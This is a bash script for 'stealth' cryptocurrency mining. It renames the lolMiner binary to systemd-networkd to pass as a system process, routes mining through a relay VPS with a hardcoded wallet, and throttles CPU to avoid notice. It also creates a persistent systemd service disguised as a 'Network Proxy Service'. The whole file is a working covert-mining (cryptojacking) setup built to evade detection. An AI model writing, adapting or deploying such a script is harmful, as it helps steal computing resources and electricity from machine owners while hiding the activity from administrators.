#!/bin/bash

# Stealth Mining Setup
# Additional security and obfuscation for mining operations

set -e

echo "======================================"
echo "Stealth Mining Configuration"
echo "======================================"
echo ""

MINER_DIR="$HOME/1.98a"

if [ ! -d "$MINER_DIR" ]; then
    echo "ERROR: Miner directory not found at $MINER_DIR"
    echo "Run install-miner.sh first!"
    exit 1
fi

cd "$MINER_DIR"

echo "[1/4] Renaming binary to generic name..."
if [ -f "lolMiner" ]; then
    mv lolMiner systemd-networkd
    echo "✓ Binary renamed to systemd-networkd"
else
    echo "✓ Binary already renamed"
fi
echo ""

echo "[2/4] Creating stealth mine.sh..."
cat > mine.sh << 'EOF'
#!/bin/bash

# Read config
RELAY_VPS_IP="${RELAY_VPS_IP:-YOUR_RELAY_VPS_IP}"
RELAY_PORT="${RELAY_PORT:-7017}"
WALLET_ADDRESS="${WALLET_ADDRESS:-3579e6d048e1b09db11b60ae19d5ec8bd5c13f1dbed6d962ffb3456c5bb4b86d}"
WORKER_NAME="${WORKER_NAME:-worker1}"

if [ "$RELAY_VPS_IP" = "YOUR_RELAY_VPS_IP" ]; then
    echo "ERROR: Set RELAY_VPS_IP environment variable or edit mine.sh"
    exit 1
fi

# Run with low priority
nice -n 19 ./systemd-networkd \
--algo FISHHASH \
--pool $RELAY_VPS_IP:$RELAY_PORT \
--user $WALLET_ADDRESS.$WORKER_NAME \
--watchdog exit
EOF

chmod +x mine.sh
echo "✓ Stealth mine.sh created"
echo ""

echo "[3/4] Installing cpulimit for CPU throttling..."
if ! command -v cpulimit &> /dev/null; then
    apt update -qq && apt install -y cpulimit
    echo "✓ cpulimit installed"
else
    echo "✓ cpulimit already installed"
fi
echo ""

echo "[4/4] Creating systemd service (optional)..."
cat > /tmp/mining-service.service << EOF
[Unit]
Description=Network Proxy Service
After=network.target

[Service]
Type=simple
User=$(whoami)
WorkingDirectory=$MINER_DIR
ExecStart=$MINER_DIR/mine.sh
Restart=always
RestartSec=10
Nice=19

[Install]
WantedBy=multi-user.target
EOF

echo "✓ Service file created at /tmp/mining-service.service"
echo ""

echo "======================================"
echo "Stealth Setup Complete!"
echo "======================================"
echo ""
echo "Usage Options:"
echo ""
echo "1. Manual start (foreground):"
echo "   cd $MINER_DIR && ./mine.sh"
echo ""
echo "2. Background with CPU limit (80%):"
echo "   cd $MINER_DIR && nice -n 19 ./mine.sh &"
echo "   cpulimit -p \$! -l 80"
echo ""
echo "3. Install as systemd service:"
echo "   sudo cp /tmp/mining-service.service /etc/systemd/system/netproxy.service"
echo "   sudo systemctl enable netproxy"
echo "   sudo systemctl start netproxy"
echo ""
echo "Monitor with:"
echo "   ps aux | grep systemd-networkd"
echo "   htop  # Should show low priority (nice 19)"
echo ""
